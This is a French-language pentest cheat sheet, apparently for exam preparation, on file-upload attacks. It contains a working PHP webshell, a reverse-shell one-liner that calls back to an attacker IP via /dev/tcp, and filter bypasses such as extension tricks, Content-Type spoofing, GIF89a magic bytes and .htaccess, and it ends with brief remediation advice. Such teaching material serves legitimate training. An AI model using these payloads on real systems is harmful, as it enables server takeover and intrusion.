---
technique: "File Upload — Webshell & bypass"
os: Web
categorie: Upload de fichiers
tags: [web, file-upload, webshell, rce, bypass]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# File Upload — Webshell & RCE

Principe : un formulaire d'upload qui ne valide pas correctement les fichiers permet de **déposer un webshell** (fichier exécutable côté serveur) → **RCE**. C'est un des footholds les plus fréquents.

---

## 1. Le webshell de base
```php
<?php system($_GET['cmd']); ?>
```
Après upload, on l'appelle : `http://cible/uploads/shell.php?cmd=id`
Puis on passe à un **reverse shell** :
```bash
# côté attaquant
nc -lvnp 4444
# via le webshell
?cmd=bash -c 'bash -i >%26 /dev/tcp/MON_IP/4444 0>%261'
```
Reverse shells prêts : [revshells.com](https://www.revshells.com), ou `pentestmonkey php-reverse-shell.php`.

---

## 2. Contourner les filtres

**Filtre sur l'extension** — teste d'autres extensions PHP exécutables :
```
.php .php3 .php4 .php5 .phtml .pht .phar
```

**Double extension** :
```
shell.php.jpg      shell.jpg.php
```

**Filtre sur le Content-Type** (dans Burp, change l'en-tête) :
```
Content-Type: image/png     (alors que le fichier est du PHP)
```

**Magic bytes** (le serveur vérifie le contenu) — ajoute une signature d'image en tête :
```
GIF89a;
<?php system($_GET['cmd']); ?>
```
(`GIF89a` fait passer le fichier pour un GIF, le PHP s'exécute quand même)

**Bypass par null byte / caractères** (vieux PHP) :
```
shell.php%00.jpg
shell.php;.jpg
```

**.htaccess** (si uploadable) — forcer l'exécution d'une extension custom :
```apache
AddType application/x-httpd-php .jpg
```
puis upload `shell.jpg` contenant du PHP.

---

## 3. Méthode en examen
1. Upload un fichier légitime → observe **où il atterrit** (`/uploads/`, nom conservé ou renommé ?).
2. Teste l'upload d'un `.php` simple → si bloqué, applique les bypass un par un (extension → Content-Type → magic bytes → .htaccess).
3. Une fois le webshell en place → `?cmd=id` → reverse shell → privesc.

## Pièges
- Si le fichier est **renommé** (hash) et l'extension forcée en `.jpg`, l'exécution PHP échoue → cherche un `.htaccess` ou un autre vecteur.
- Repère le **dossier d'upload** avec gobuster si le chemin n'est pas évident.

## Remédiation
- Whitelist stricte d'extensions + vérif du **vrai type MIME** côté serveur.
- Renommer les fichiers, les stocker **hors webroot** ou sans droit d'exécution.
